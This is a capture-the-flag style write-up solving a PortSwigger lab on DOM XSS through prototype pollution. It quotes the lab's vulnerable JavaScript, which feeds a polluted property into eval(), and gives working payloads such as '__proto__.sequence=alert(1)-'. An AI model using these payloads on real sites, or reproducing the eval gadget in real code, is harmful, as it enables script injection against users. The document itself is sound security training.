# Lab: DOM XSS via an alternative prototype pollution vector

### Instructions

This lab is vulnerable to DOM XSS via client-side prototype pollution. To solve the lab:

1. Find a source that you can use to add arbitrary properties to the global Object.prototype.

2. Identify a gadget property that allows you to execute arbitrary JavaScript.

3.  Combine these to call alert().

You can solve this lab manually in your browser, or use DOM Invader to help you. 

Hint:

Pay attention to the XSS context. You need to adjust your payload slightly to ensure that the JavaScript syntax remains valid following your injection. 

### Solution

Trying to pollute `Object.prototype` with:

```
/?__proto__[foo]=bar
```

We see our property has not been created in the devtools console:

```
Object.prototype
Object { … }
```

Changing our syntax to:

```
https://0a77009603e5273180fa3f98006c00f6.web-security-academy.net/?__proto__.foo=bar
```

We see now we have created a property:

```
Object.prototype
Object { foo: "bar", … }
```

In the devtools we see the file `searchLoggerAlternative.js`

```js
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    window.macros = {};
    window.manager = {params: $.parseParams(new URL(location)), macro(property) {
            if (window.macros.hasOwnProperty(property))
                return macros[property]
        }};
    let a = manager.sequence || 1;
    manager.sequence = a + 1;

    eval('if(manager && manager.sequence){ manager.macro('+manager.sequence+') }');

    if(manager.params && manager.params.search) {
        await logQuery('/logger', manager.params);
    }
}

window.addEventListener("load", searchLogger);
```

This code introduces a potential DOM-based XSS vulnerability through prototype pollution, with the dangerous operation being `eval()`.

- `$.parseParams(new URL(location))` parses URL parameters into manager.params.
-  `manager.sequence` can inherit a polluted value from `Object.prototype` if prototype pollution is possible.
-  `a = manager.sequence || 1` reads that inherited value.
- `manager.sequence = a + 1` then uses the value in subsequent logic.
- The `eval()` statement dynamically constructs JavaScript using manager.sequence.

Trying something like:

```
/?__proto__.sequence=alert(1)
```

Fails with an error:

```
SyntaxError: missing ) after argument list
```

If we set a breakpoint the what is actually being passed in our payload is:

```
alert(1)1
```

Let's update this to:

```
https://0a77009603e5273180fa3f98006c00f6.web-security-academy.net/?__proto__.sequence=alert(1)-
```

Which throws the alert and solves the lab.

### Python Solution

See `proto_03.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Prototype_Pollution/Proto_03_dom_xss_via_an_alternative_prototype_pollution_vector]
└─$ python proto_03.py https://0ac3009904fee70980d4674500e8000a.web-security-academy.net/
[*] Performing prototype pollution to DOM XSS alert
[+] Lab solved!
```